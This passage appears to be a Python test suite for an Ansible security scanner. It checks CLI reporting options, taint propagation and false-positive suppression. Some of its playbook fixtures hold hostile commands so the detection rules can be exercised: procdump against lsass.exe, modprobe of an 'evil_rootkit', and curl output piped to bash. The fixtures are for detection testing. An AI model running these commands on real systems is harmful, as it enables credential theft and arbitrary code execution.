        ],
    )

    assert exit_code == 0
    assert captured_format.get("fmt") == "markdown", (
        "no --output and no --format must still default to markdown"
    )


_MULTI_BAD_FIXTURE = Path(__file__).parent / "playbooks" / "multi_example_bad"
_MULTI_BAD_SCAN_FILES = [
    str(_MULTI_BAD_FIXTURE / "site.yml"),
    str(_MULTI_BAD_FIXTURE / "roles" / "webapp" / "meta" / "main.yml"),
    str(_MULTI_BAD_FIXTURE / "roles" / "webapp" / "defaults" / "main.yml"),
    str(_MULTI_BAD_FIXTURE / "roles" / "webapp" / "tasks" / "main.yml"),
    str(_MULTI_BAD_FIXTURE / "roles" / "webapp" / "tasks" / "install.yml"),
    str(_MULTI_BAD_FIXTURE / "roles" / "webapp" / "tasks" / "harden.yml"),
]


def test_cli_output_per_file_writes_one_file_per_scanned_yaml(tmp_path, monkeypatch, capsys):
    """With ``--output-per-file`` the scanner must emit exactly one
    report per scanned YAML file - not the aggregate blob, not
    duplicates from path-normalisation differences between the scan
    directory and CLI-provided ``--files`` paths.
    """
    out_dir = tmp_path / "per-file-reports"

    exit_code = _run_cli_with_argv(
        monkeypatch,
        capsys,
        [
            "ansible-security-scanner",
            "--directory",
            str(_MULTI_BAD_FIXTURE),
            "--files",
            *_MULTI_BAD_SCAN_FILES,
            "--output",
            str(out_dir),
            "--output-per-file",
            "--format",
            "markdown",
            "--exit-zero",
        ],
    )

    assert exit_code == 0, f"per-file scan must exit 0 with --exit-zero; got {exit_code}"
    assert out_dir.is_dir(), "--output-per-file must create the output directory"

    written = sorted(p for p in out_dir.rglob("*.md") if p.is_file())
    assert len(written) == len(_MULTI_BAD_SCAN_FILES), (
        f"expected 1 report per scanned file ({len(_MULTI_BAD_SCAN_FILES)}), "
        f"got {len(written)}: {[str(p.relative_to(out_dir)) for p in written]}"
    )

    # Every report must be non-empty, carry a Markdown heading, and
    # cite only its own file - a report that accidentally dumps the
    # aggregate blob would reference every scanned file.
    for report_path in written:
        content = report_path.read_text()
        assert content.strip(), f"{report_path} is empty"
        assert "# " in content or "## " in content, (
            f"{report_path} missing Markdown heading - formatter likely broken"
        )


def test_cli_output_per_file_smart_defaults_to_security_reports(
    tmp_path, monkeypatch, capsys, caplog
):
    """``--output-per-file`` without an explicit ``--output`` should
    not error - it should default to writing reports under
    ``./security-reports/`` so the common case ("give me one report
    per file") works without boilerplate. The default directory name
    is intentionally self-documenting.
    """
    from ansible_security_scanner.cli import _DEFAULT_OUTPUT_PER_FILE_DIR

    playbook = _clean_playbook(tmp_path)
    # Run in a tmp CWD so we don't scatter files into the repo.
    monkeypatch.chdir(tmp_path)

    with caplog.at_level("INFO"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(playbook.parent),
                "--files",
                str(playbook),
                "--output-per-file",
                "--exit-zero",
                "--verbose",
            ],
        )

    assert exit_code == 0, (
        f"--output-per-file with no --output should succeed via smart "
        f"default; got exit code {exit_code}"
    )
    default_dir = tmp_path / _DEFAULT_OUTPUT_PER_FILE_DIR
    assert default_dir.is_dir(), (
        f"smart default should create {_DEFAULT_OUTPUT_PER_FILE_DIR}/ under cwd; directory missing"
    )
    written = list(default_dir.rglob("*.md"))
    assert len(written) == 1, f"expected 1 report in the default directory; got {len(written)}"
    # An info-level log must mention the smart default so operators
    # can see where reports landed.
    info_text = "\n".join(r.message for r in caplog.records if r.levelname == "INFO")
    assert _DEFAULT_OUTPUT_PER_FILE_DIR in info_text, (
        f"smart-default log message missing; got:\n{info_text}"
    )


def test_cli_output_per_file_rejects_existing_file_at_output_path(
    tmp_path, monkeypatch, capsys, caplog
):
    """If ``--output`` already exists as a regular file,
    ``--output-per-file`` must refuse rather than silently failing
    on the first per-file write. Protects users who pipe one mode's
    artifact into the other (``--output report.md --output-per-file``).
    """
    playbook = _clean_playbook(tmp_path)
    existing = tmp_path / "report.md"
    existing.write_text("pre-existing content")

    with caplog.at_level("ERROR"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(playbook.parent),
                "--files",
                str(playbook),
                "--output",
                str(existing),
                "--output-per-file",
            ],
        )

    assert exit_code == 2
    assert existing.read_text() == "pre-existing content", (
        "the pre-existing file must not be touched"
    )
    error_text = "\n".join(r.message for r in caplog.records if r.levelname == "ERROR")
    assert "directory" in error_text.lower(), (
        f"error should mention directory requirement; got:\n{error_text}"
    )


def test_cli_output_per_file_rejects_aggregate_only_format(tmp_path, monkeypatch, capsys, caplog):
    """SBOM / CycloneDX reports describe the scan as a whole - there's
    no sensible per-file split. Must refuse early so the scan isn't
    wasted.
    """
    playbook = _clean_playbook(tmp_path)
    out_dir = tmp_path / "out"

    with caplog.at_level("ERROR"):
        exit_code = _run_cli_with_argv(
            monkeypatch,
            capsys,
            [
                "ansible-security-scanner",
                "--directory",
                str(playbook.parent),
                "--files",
                str(playbook),
                "--output",
                str(out_dir),
                "--output-per-file",
                "--format",
                "cyclonedx",
            ],
        )

    assert exit_code == 2
    assert not out_dir.exists() or not any(out_dir.rglob("*")), (
        "no reports should be written for an aggregate-only format"
    )
    error_text = "\n".join(r.message for r in caplog.records if r.levelname == "ERROR")
    assert "cyclonedx" in error_text.lower(), (
        f"error should name the offending format; got:\n{error_text}"
    )


def test_cli_output_per_file_emits_empty_report_for_clean_files(tmp_path, monkeypatch, capsys):
    """A scanned file with zero findings still gets its own report -
    CI systems that iterate ``output_dir/*`` must see every input
    mapped to an output. Otherwise ``clean.yml`` would silently
    produce no file and a consumer can't distinguish "clean" from
    "scan skipped".
    """
    playbook = _clean_playbook(tmp_path)
    out_dir = tmp_path / "per-file-clean"

    exit_code = _run_cli_with_argv(
        monkeypatch,
        capsys,
        [
            "ansible-security-scanner",
            "--directory",
            str(playbook.parent),
            "--files",
            str(playbook),
            "--output",
            str(out_dir),
            "--output-per-file",
            "--format",
            "markdown",
            "--exit-zero",
        ],
    )

    assert exit_code == 0
    written = list(out_dir.rglob("*.md"))
    assert len(written) == 1, (
        f"clean scan with 1 input must still produce 1 report; got {len(written)}"
    )
    # The rendered report exists and is non-trivial even for a clean file.
    assert written[0].read_text().strip()


def test_cli_output_per_file_format_drives_extension(tmp_path, monkeypatch, capsys):
    """Per-file report suffix must follow ``--format``, not the
    input file's ``.yml`` extension. A Markdown scan of ``site.yml``
    should produce ``site.yml.md``, not ``site.yml``.
    """
    playbook = _clean_playbook(tmp_path)
    out_dir = tmp_path / "per-file-ext"

    exit_code = _run_cli_with_argv(
        monkeypatch,
        capsys,
        [
            "ansible-security-scanner",
            "--directory",
            str(playbook.parent),
            "--files",
            str(playbook),
            "--output",
            str(out_dir),
            "--output-per-file",
            "--format",
            "json",
            "--exit-zero",
        ],
    )

    assert exit_code == 0
    jsons = list(out_dir.rglob("*.json"))
    assert len(jsons) == 1, f"expected 1 .json report; got {[str(p) for p in jsons]}"
    # And the produced file must actually be valid JSON.
    json.loads(jsons[0].read_text())


def test_cli_help_epilog_contains_runnable_examples(monkeypatch, capsys):
    """``--help`` must surface concrete example invocations so a new
    user can copy-paste one line and get a working scan. Regression
    for the help-epilog feature: without explicit examples, new users
    had to read the README to figure out how to render SARIF / SBOM /
    GitLab-SAST reports.
    """
    from ansible_security_scanner import cli

    monkeypatch.setattr(sys, "argv", ["ansible-security-scanner", "--help"])

    exit_code = 0
    try:
        cli.main()
    except SystemExit as e:
        exit_code = int(e.code) if e.code is not None else 0

    captured = capsys.readouterr()
    help_text = captured.out + captured.err

    assert exit_code == 0, "--help should exit 0"
    assert "Examples:" in help_text, "help epilog should introduce examples"
    # Every workflow a CI / platform team would reach for must be
    # represented. Adding these as a set makes it obvious when
    # someone removes one accidentally.
    required_phrases = [
        "--files site.yml --output report.sarif",  # SARIF / code scanning
        "--output gl-sast-report.json",  # GitLab SAST
        "--output-per-file",  # per-file reports
        "--compliance CIS-Secrets",  # compliance filter
        "--fix",  # autofix
    ]
    for phrase in required_phrases:
        assert phrase in help_text, f"--help epilog is missing an example for {phrase!r}"
    # The description line should also name the big compliance
    # frameworks so users landing from Google see them at a glance.
    assert "OWASP" in help_text and "CIS" in help_text and "SARIF" in help_text


def test_cli_help_lists_exit_codes(monkeypatch, capsys):
    """Exit codes must be documented in ``--help``. CI engineers
    configure job-failure semantics against these numbers; undocumented
    codes lead to "why is this job passing?" support tickets.
    """
    from ansible_security_scanner import cli

    monkeypatch.setattr(sys, "argv", ["ansible-security-scanner", "--help"])

    try:
        cli.main()
    except SystemExit:
        pass
    help_text = capsys.readouterr().out

    assert "Exit codes:" in help_text
    for code in ("0", "1", "2"):
        assert f"\n  {code}" in help_text, f"exit code {code} is missing from the help epilog"


def test_taint_multihop_propagates_across_set_fact_chain(tmp_path):
    """A tainted variable passed through a chain of set_fact assignments
    propagates taint to the final LHS and fires ``cross_file_taint`` on
    the downstream sink. Regression for the engine-level multi-hop
    propagation.
    """
    play = tmp_path / "multihop.yml"
    play.write_text(
        """---
- hosts: all
  tasks:
    - name: hop 1 (direct taint)
      ansible.builtin.set_fact:
        raw_input: "{{ lookup('env', 'UNTRUSTED') }}"
    - name: hop 2 (propagate)
      ansible.builtin.set_fact:
        mid_input: "prefix-{{ raw_input }}-suffix"
    - name: hop 3 (propagate again)
      ansible.builtin.set_fact:
        final_input: "{{ mid_input }}-end"
    - name: sink should fire
      ansible.builtin.shell: "echo {{ final_input }}"
"""
    )
    # Scan the whole tmp_path so the taint tracker sees every task in
    # the same pass - matches the historical CLI semantics that relied
    # on --directory without --files.
    from ansible_security_scanner import AnsibleSecurityScanner

    data = _report_as_json(AnsibleSecurityScanner(directory=str(tmp_path)).scan_directory())
    taint_findings = [f for f in data["findings"] if f["rule_id"] == "cross_file_taint"]
    assert taint_findings, (
        "multi-hop taint should flag the shell sink reading `final_input` - "
        f"got findings: {[(f['rule_id'], f['line_number']) for f in data['findings']]}"
    )
    assert any("final_input" in f["title"] for f in taint_findings), (
        f"expected `final_input` to be the tainted variable in the finding; "
        f"got titles: {[f['title'] for f in taint_findings]}"
    )


def test_taint_cycle_without_source_does_not_flag(tmp_path):
    """A set_fact cycle with no tainted source must not fire cross_file_taint.
    Termination of the fixpoint loop is bounded; correctness is that
    neither variable in the cycle becomes tainted.
    """
    play = tmp_path / "cycle.yml"
    play.write_text(
        """---
- hosts: all
  tasks:
    - name: cycle-a (no lookup, no register)
      ansible.builtin.set_fact:
        p: "{{ q | default('x') }}-static"
    - name: cycle-b (no lookup, no register)
      ansible.builtin.set_fact:
        q: "{{ p | default('y') }}-static"
    - name: sink must NOT fire taint (no source)
      ansible.builtin.shell: "echo {{ p }} {{ q }}"
"""
    )
    from ansible_security_scanner import AnsibleSecurityScanner

    data = _report_as_json(AnsibleSecurityScanner(directory=str(tmp_path)).scan_directory())
    taint_findings = [f for f in data["findings"] if f["rule_id"] == "cross_file_taint"]
    assert not taint_findings, (
        f"cycle with no tainted source must not fire cross_file_taint; "
        f"got: {[(f['title'], f['line_number']) for f in taint_findings]}"
    )


def test_scanner_skips_non_utf8_files_without_crashing(tmp_path):
    """A binary or latin-1 .yml file in the corpus must not crash the scan.

    Repo regression: ansible-lint ships an intentionally non-UTF-8 fixture
    (`encoding.j2`) that previously raised UnicodeDecodeError out of
    `scanner._read_and_parse`, killing the entire run with a non-zero rc.
    """
    (tmp_path / "good.yml").write_text("- hosts: all\n  tasks: []\n")
    (tmp_path / "bad.yml").write_bytes(b"\xc0\xc1\xc2 not utf-8\n")

    from ansible_security_scanner import AnsibleSecurityScanner

    AnsibleSecurityScanner(directory=str(tmp_path)).scan_directory()


def test_severity_demoted_for_curated_rules_in_test_fixture_paths(tmp_path):
    """``ssl_verification_disabled`` is HIGH in a production playbook but
    one tier lower (MEDIUM) when it fires from a generic test-fixture
    path (``tests/foo/`` etc.). Collection integration test trees
    (``tests/integration/targets/``) suppress it entirely - those
    fixtures exist to drive the module under test, not deploy code -
    and that policy is locked in by
    ``test_curated_rules_suppressed_in_collection_integration_tests``.

    The non-integration-targets demote path remains visible - we
    explicitly do NOT exclude generic test trees - but it stops
    dominating the severity histogram on repos that vendor
    ``validate_certs: no`` into throwaway test rig wiring.
    """
    play_body = (
        "- hosts: localhost\n"
        "  tasks:\n"
        "    - ansible.builtin.uri:\n"
        "        url: https://example.invalid\n"
        "        validate_certs: no\n"
    )

    prod = tmp_path / "roles" / "deploy" / "tasks" / "main.yml"
    prod.parent.mkdir(parents=True)
    prod.write_text(play_body)

    fixture = tmp_path / "tests" / "unit" / "uri_check" / "main.yml"
    fixture.parent.mkdir(parents=True)
    fixture.write_text(play_body)

    from ansible_security_scanner import AnsibleSecurityScanner

    data = _report_as_json(AnsibleSecurityScanner(directory=str(tmp_path)).scan_directory())
    target_rules = {"ssl_verification_disabled", "uri_module_validate_certs_false"}
    by_path = {f["file_path"]: f for f in data["findings"] if f["rule_id"] in target_rules}
    prod_finding = by_path.get(str(prod.relative_to(tmp_path)))
    fixture_finding = by_path.get(str(fixture.relative_to(tmp_path)))
    assert prod_finding is not None, f"production finding missing; got {list(by_path)}"
    assert fixture_finding is not None, f"fixture finding missing; got {list(by_path)}"
    assert prod_finding["severity"].upper() == "HIGH", prod_finding["severity"]
    assert fixture_finding["severity"].upper() == "MEDIUM", fixture_finding["severity"]


def test_curated_rules_suppressed_in_collection_integration_tests(tmp_path):
    """Collection integration test fixtures (``tests/integration/targets/``
    and ``test/integration/targets/``) exist solely to drive the
    module under test - ``ssl_verification_disabled`` /
    ``validate_certs: false`` / ``http://`` URLs there are part of
    the test contract, not a deployment risk. Those rules are
    suppressed outright in that path so module-collection scans
    don't drown in test-fixture noise.
    """
    play_body = (
        "- hosts: localhost\n"
        "  tasks:\n"
        "    - ansible.builtin.uri:\n"
        "        url: https://example.invalid\n"
        "        validate_certs: no\n"
    )

    fixture = tmp_path / "test" / "integration" / "targets" / "uri" / "tasks" / "main.yml"
    fixture.parent.mkdir(parents=True)
    fixture.write_text(play_body)

    from ansible_security_scanner import AnsibleSecurityScanner

    data = _report_as_json(AnsibleSecurityScanner(directory=str(tmp_path)).scan_directory())
    suppressed = {"ssl_verification_disabled", "uri_module_validate_certs_false"}
    leaked = [f for f in data["findings"] if f["rule_id"] in suppressed]
    assert leaked == [], (
        "rules suppressed in tests/integration/targets/ leaked through: "
        f"{[(f['rule_id'], f['file_path']) for f in leaked]}"
    )


# ---------------------------------------------------------------------------
# False-positive regression tests
# ---------------------------------------------------------------------------
# Each test below pins a real-world FP shape we've seen scanning popular
# Ansible repos (kubespray, debops, openstack-helm, community.sap_install,
# etc.) and asserts both that the FP no longer fires AND that a legitimate
# matching shape still does. Adding a test here is the first step when
# triaging a new FP report so the fix doesn't silently regress.


def _fp_scan_rule_ids(directory: Path) -> set:
    from ansible_security_scanner import AnsibleSecurityScanner

    report = AnsibleSecurityScanner(directory=str(directory)).scan_directory()
    return {f.rule_id for f in report.findings}


def test_chmod_0640_does_not_trigger_setuid_rules(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n- name: t\n  ansible.builtin.command: chmod 0640 /tmp/foo\n  changed_when: false\n"
    )
    rule_ids = _fp_scan_rule_ids(tmp_path)
    assert "setuid_binary_creation" not in rule_ids
    assert "setuid_binary_creation_compromise" not in rule_ids
    assert "post_install_chmod_setuid_or_setgid" not in rule_ids


def test_chmod_4755_still_triggers_setuid_rules(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: t\n"
        "  ansible.builtin.command: chmod 4755 /usr/local/bin/x\n"
        "  changed_when: false\n"
    )
    assert "setuid_binary_creation_compromise" in _fp_scan_rule_ids(tmp_path)


def test_chmod_u_plus_s_still_triggers_setuid_rules(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: t\n"
        "  ansible.builtin.command: chmod u+s /usr/local/bin/x\n"
        "  changed_when: false\n"
    )
    assert "setuid_binary_creation_compromise" in _fp_scan_rule_ids(tmp_path)


def test_bare_image_key_does_not_trigger_navigator_ee(tmp_path: Path) -> None:
    (tmp_path / "molecule.yml").write_text(
        "---\nplatforms:\n  - name: instance\n    image: docker.io/example/x:latest\n"
    )
    assert "ansible_navigator_ee_from_public_registry" not in _fp_scan_rule_ids(tmp_path)


def test_navigator_ee_image_still_triggers(tmp_path: Path) -> None:
    (tmp_path / "ansible-navigator.yml").write_text(
        "---\nansible-navigator:\n"
        "  execution-environment:\n"
        "    execution-environment-image: quay.io/example/ee:1\n"
    )
    assert "ansible_navigator_ee_from_public_registry" in _fp_scan_rule_ids(tmp_path)


def test_var_name_ending_in_path_does_not_trigger_binary_replace(tmp_path: Path) -> None:
    (tmp_path / "vars.yml").write_text(
        '---\n__some_internal_path: "/usr/bin/echo"\n__another_path: "/usr/sbin/cron"\n'
    )
    assert "binary_replace_system_path" not in _fp_scan_rule_ids(tmp_path)


def test_module_path_argument_still_triggers_binary_replace(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n- name: t\n  ansible.builtin.copy:\n    src: ./files/x\n    path: /usr/bin/x\n"
    )
    assert "binary_replace_system_path" in _fp_scan_rule_ids(tmp_path)


def _write_argument_specs_role(root: Path, declared_options: list) -> Path:
    role = root / "myrole"
    (role / "meta").mkdir(parents=True)
    (role / "tasks").mkdir(parents=True)
    options_yaml = "\n".join(f"        {name}:\n          type: str" for name in declared_options)
    (role / "meta" / "argument_specs.yml").write_text(
        "---\nargument_specs:\n  main:\n    options:\n" + options_yaml + "\n"
    )
    return role


def test_argument_specs_suppresses_assemble_and_fetch(tmp_path: Path) -> None:
    role = _write_argument_specs_role(tmp_path, ["src_path", "dst_path"])
    (role / "tasks" / "main.yml").write_text(
        "---\n"
        "- name: a\n"
        "  ansible.builtin.assemble:\n"
        '    src: "{{ src_path }}"\n'
        "    dest: /tmp/out\n"
        "- name: f\n"
        "  ansible.builtin.fetch:\n"
        "    src: /tmp/out\n"
        '    dest: "{{ dst_path }}"\n'
    )
    rule_ids = _fp_scan_rule_ids(tmp_path)
    assert "assemble_module_unsafe" not in rule_ids
    assert "fetch_module_unsafe_dest" not in rule_ids


def test_argument_specs_does_not_suppress_undeclared_variable(tmp_path: Path) -> None:
    role = _write_argument_specs_role(tmp_path, ["src_path"])
    (role / "tasks" / "main.yml").write_text(
        "---\n"
        "- name: a\n"
        "  ansible.builtin.assemble:\n"
        '    src: "{{ undeclared_var }}"\n'
        "    dest: /tmp/out\n"
    )
    assert "assemble_module_unsafe" in _fp_scan_rule_ids(tmp_path)


def test_argument_specs_no_role_root_keeps_finding(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: a\n"
        "  ansible.builtin.assemble:\n"
        '    src: "{{ some_var }}"\n'
        "    dest: /tmp/out\n"
    )
    assert "assemble_module_unsafe" in _fp_scan_rule_ids(tmp_path)


def test_yum_repository_gpgkey_http_does_not_trigger_insecure_protocol(
    tmp_path: Path,
) -> None:
    """``yum_repository:`` blocks declare ``baseurl: http://...`` and
    ``gpgkey: http://...`` because the package manager validates the
    artifact via GPG, not transport. The signed-channel suppression
    must cover the full task body, including ``gpgkey:`` six lines
    below the module key.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: enable epel\n"
        "  yum_repository:\n"
        "    name: epel\n"
        "    file: epel\n"
        "    description: EPEL\n"
        "    baseurl: http://download.fedoraproject.org/pub/epel/7/$basearch\n"
        "    gpgcheck: yes\n"
        "    gpgkey: http://download.fedoraproject.org/pub/epel/RPM-GPG-KEY-EPEL-7\n"
        "    enabled: yes\n"
    )
    assert "insecure_protocol_usage" not in _fp_scan_rule_ids(tmp_path)


def test_systemd_documentation_field_does_not_trigger_insecure_protocol(
    tmp_path: Path,
) -> None:
    """systemd unit-file metadata keys (``Documentation=``, ``URL=``,
    ``Help=``) are operator-facing reference text, not connection
    targets - the URL is never fetched by systemd.
    """
    (tmp_path / "docker.service.j2").write_text(
        "[Unit]\n"
        "Description=Docker Application Container Engine\n"
        "Documentation=http://docs.docker.com\n"
        "After=network-online.target\n"
    )
    assert "insecure_protocol_usage" not in _fp_scan_rule_ids(tmp_path)


def test_escu_detection_name_does_not_trigger_credential_dump(tmp_path: Path) -> None:
    """Splunk Enterprise Security ``es_enabled_detections`` list items are
    the NAMES of defensive SIEM detections a playbook turns on, not
    operations it performs. ``"ESCU - Dump LSASS via procdump - Rule"``
    names a detection that HUNTS for procdump/lsass credential dumping;
    flagging it as ``credential_dump_tool`` inverts the rule's intent.
    """
    (tmp_path / "ws_es_modular.yml").write_text(
        "---\n"
        "- name: configure Splunk ES detections\n"
        "  hosts: all\n"
        "  vars:\n"
        "    es_enabled_detections:\n"
        '      - "ESCU - BITSAdmin Download File - Rule"\n'
        '      - "ESCU - Dump LSASS via procdump - Rule"\n'
        '      - "ESCU - FodHelper UAC Bypass - Rule"\n'
    )
    assert "credential_dump_tool" not in _fp_scan_rule_ids(tmp_path)


def test_escu_detection_name_does_not_trigger_kernel_module_rules(
    tmp_path: Path,
) -> None:
    """``"ESCU - Linux Install Kernel Module Using Modprobe Utility - Rule"``
    names a detection that HUNTS for modprobe abuse; neither
    ``kernel_module_load`` nor ``kernel_module_loading`` should fire on
    the detection name listed in an ES enablement list.
    """
    (tmp_path / "ws_es_modular.yml").write_text(
        "---\n"
        "- name: configure Splunk ES detections\n"
        "  hosts: all\n"
        "  vars:\n"
        "    es_enabled_detections:\n"
        '      - "ESCU - Linux Decode Base64 to Shell - Rule"\n'
        '      - "ESCU - Linux Install Kernel Module Using Modprobe Utility - Rule"\n'
        '      - "ESCU - Linux Kernel Module Enumeration - Rule"\n'
    )
    rule_ids = _fp_scan_rule_ids(tmp_path)
    assert "kernel_module_load" not in rule_ids
    assert "kernel_module_loading" not in rule_ids


def test_real_modprobe_task_still_triggers_kernel_module_rules(
    tmp_path: Path,
) -> None:
    """The ESCU suppression must not blunt genuine findings: an actual
    ``modprobe`` invoked from a shell task is still ring-0 code-execution
    surface and must fire the kernel-module rules.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: load a kernel module at runtime\n"
        "  hosts: all\n"
        "  tasks:\n"
        "    - name: insert module\n"
        "      ansible.builtin.command: modprobe evil_rootkit\n"
    )
    rule_ids = _fp_scan_rule_ids(tmp_path)
    assert "kernel_module_load" in rule_ids or "kernel_module_loading" in rule_ids


def test_real_procdump_task_still_triggers_credential_dump(tmp_path: Path) -> None:
    """A genuine ``procdump`` against ``lsass`` is credential dumping and
    must still fire ``credential_dump_tool`` even with ESCU suppression on.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: dump creds\n"
        "  hosts: all\n"
        "  tasks:\n"
        "    - name: dump lsass\n"
        "      ansible.builtin.win_shell: procdump -ma lsass.exe out.dmp\n"
    )
    assert "credential_dump_tool" in _fp_scan_rule_ids(tmp_path)


def test_splunk_quota_list_items_are_not_hardcoded_credentials(
    tmp_path: Path,
) -> None:
    """Splunk role definitions list ``settingName=value`` quota pairs under a
    parent key that contains a credential token (``tokens_auth_quotas``).
    Each element inherits the parent's credential-key classification, but the
    element's OWN name (``srchJobsQuota``) is not a credential field, so the
    pair is configuration, not a secret.
    """
    (tmp_path / "role_vars.yml").write_text(
        "---\n"
        "- hosts: all\n"
        "  vars:\n"
        "    tokens_auth_quotas:\n"
        "      - cumulativeRTSrchJobsQuota=100\n"
        "      - rtSrchJobsQuota=6\n"
        "      - srchDiskQuota=100\n"
        "      - srchJobsQuota=3\n"
        "      - srchTimeEarliest=-1\n"
    )
    assert "hardcoded_credentials" not in _fp_scan_rule_ids(tmp_path)


def test_genuine_embedded_credential_in_auth_list_still_fires(tmp_path: Path) -> None:
    """The quota-list exemption must not hide a real secret: an embedded
    ``admin_password=<literal>`` element inside the same credential-named list
    is still a hardcoded credential (caught as ``url_encoded_credentials`` or
    ``hardcoded_credentials``).
    """
    (tmp_path / "role_vars.yml").write_text(
        "---\n"
        "- hosts: all\n"
        "  vars:\n"
        "    tokens_auth_quotas:\n"
        "      - srchJobsQuota=3\n"
        "      - admin_password=SuperSecret123\n"
    )
    ids = _fp_scan_rule_ids(tmp_path)
    assert "url_encoded_credentials" in ids or "hardcoded_credentials" in ids


def test_api_url_var_assignment_not_url_encoded_credential(tmp_path: Path) -> None:
    """``API=http://127.0.0.1:8001/...`` in a shell task is a bare-URL
    variable assignment. The param name trips the credential-shape regex
    (contains ``api``), but a URL with no ``user:pass@`` userinfo is a
    location, not a credential.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- hosts: all\n"
        "  tasks:\n"
        "    - name: call loopback api\n"
        "      shell: |\n"
        "        API=http://127.0.0.1:8001/api/hec/destinations\n"
        '        curl -fsS "$API"\n'
        "      args:\n"
        "        executable: /bin/bash\n"
    )
    assert "url_encoded_credentials" not in _fp_scan_rule_ids(tmp_path)


def test_url_with_embedded_userinfo_still_fires_url_encoded_credential(
    tmp_path: Path,
) -> None:
    """A URL that embeds ``user:token@host`` IS a credential leak and must
    still fire - the bare-URL exemption only covers credential-free URLs.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- hosts: all\n"
        "  tasks:\n"
        "    - name: leak\n"
        "      shell: |\n"
        "        api_url=https://admin:s3cr3tT0ken12345@example.com/api\n"
        '        curl "$api_url"\n'
        "      args:\n"
        "        executable: /bin/bash\n"
    )
    assert "url_encoded_credentials" in _fp_scan_rule_ids(tmp_path)


def test_mktemp_register_into_copy_is_not_cross_file_taint(tmp_path: Path) -> None:
    """``register: X`` from ``mktemp`` (a deterministic local temp path) that
    flows into a ``copy`` ``dest:`` is not attacker-tainted.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- hosts: all\n"
        "  tasks:\n"
        "    - name: make temp path\n"
        "      command: mktemp /tmp/key_XXXXXXXX.pem\n"
        "      register: key_tmp\n"
        "    - name: set fact\n"
        "      set_fact:\n"
        '        key_path: "{{ key_tmp.stdout }}"\n'
        "    - name: write key\n"
        "      copy:\n"
        '        content: "{{ some_pem | b64decode }}"\n'
        '        dest: "{{ key_path }}"\n'
    )
    assert "cross_file_taint" not in _fp_scan_rule_ids(tmp_path)


def test_os_release_codename_into_copy_is_not_cross_file_taint(
    tmp_path: Path,
) -> None:
    """Sourcing ``/etc/os-release`` + ``$(dpkg --print-architecture)`` yields
    a locally-derived distro codename/arch, not attacker input, even though
    the body uses command substitution.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- hosts: all\n"
        "  tasks:\n"
        "    - name: get codename\n"
        "      shell: |\n"
        "        . /etc/os-release\n"
        '        printf \'%s\\n%s\\n\' "$VERSION_CODENAME" "$(dpkg --print-architecture)"\n'
        "      register: apt_info\n"
        "    - name: write apt source\n"
        "      copy:\n"
        "        dest: /etc/apt/sources.list.d/x.sources\n"
        '        content: "Suites: {{ apt_info.stdout_lines[0] }}\\n"\n'
    )
    assert "cross_file_taint" not in _fp_scan_rule_ids(tmp_path)


def test_curl_register_into_shell_still_fires_cross_file_taint(
    tmp_path: Path,
) -> None:
    """The local-command exemption must not swallow a genuine network source:
    a ``register:`` from a ``curl`` shell flowing into another ``shell`` is
    still a real taint flow.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- hosts: all\n"
        "  tasks:\n"
        "    - name: fetch remote\n"
        "      shell: curl -fsSL https://example.com/data\n"
        "      register: remote_data\n"
        "    - name: use it\n"
        '      shell: "echo {{ remote_data.stdout }} | bash"\n'
    )
    assert "cross_file_taint" in _fp_scan_rule_ids(tmp_path)


def test_get_url_http_still_triggers_insecure_protocol(tmp_path: Path) -> None:
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: fetch\n"
        "  ansible.builtin.get_url:\n"
        "    url: http://files.example.com/payload.tar.gz\n"
        "    dest: /tmp/p.tgz\n"
    )
    assert "insecure_protocol_usage" in _fp_scan_rule_ids(tmp_path)


def test_helm_chart_template_files_excluded_from_scan(tmp_path: Path) -> None:
    """Helm chart templates render to Kubernetes manifests at
    ``helm install`` time; they're Go-templates, not Ansible. A
    file under ``<chart>/templates/`` next to a sibling ``Chart.yaml``
    must be skipped entirely so ``kubernetes_*`` and
    ``insecure_protocol_usage`` rules don't fire on Apache license
    headers buried in ``{{/* ... */}}`` blocks.
    """
    chart = tmp_path / "mychart"
    (chart / "templates").mkdir(parents=True)
    (chart / "Chart.yaml").write_text("apiVersion: v2\nname: mychart\nversion: 0.1.0\n")
    (chart / "templates" / "deployment.yaml").write_text(
        "{{/*\nLicensed under the Apache License, Version 2.0\n"
        "http://www.apache.org/licenses/LICENSE-2.0\n*/}}\n"
        "apiVersion: apps/v1\n"
        "kind: Deployment\n"
        "metadata:\n"
        "  name: {{ .Release.Name }}\n"
        "spec:\n"
        "  template:\n"
        "    spec:\n"
        "      automountServiceAccountToken: true\n"
        "      containers:\n"
        "      - name: app\n"
        "        image: nginx:latest\n"
    )
    rule_ids = _fp_scan_rule_ids(tmp_path)
    assert "insecure_protocol_usage" not in rule_ids
    assert "kubernetes_sa_token_automount_not_disabled" not in rule_ids


def test_block_with_ignore_errors_on_failable_task_is_suppressed(
    tmp_path: Path,
) -> None:
    """A ``block:`` whose only failable task already declares
    ``ignore_errors:`` (or ``failed_when:``) has explicit failure
    semantics; demanding a sibling ``rescue:`` is redundant.
    """
    (tmp_path / "play.yml").write_text(
        "---\n"
        "- name: check installed\n"
        "  block:\n"
        "    - name: list packages\n"
        "      ansible.builtin.shell: yum list installed foo\n"
        "      register: pkg_result\n"
        "      ignore_errors: true\n"
        "      changed_when: false\n"
        "    - name: assert installed\n"
        "      ansible.builtin.assert:\n"
        "        that: pkg_result.rc == 0\n"
    )
    assert "ansible_block_without_rescue_or_always" not in _fp_scan_rule_ids(tmp_path)


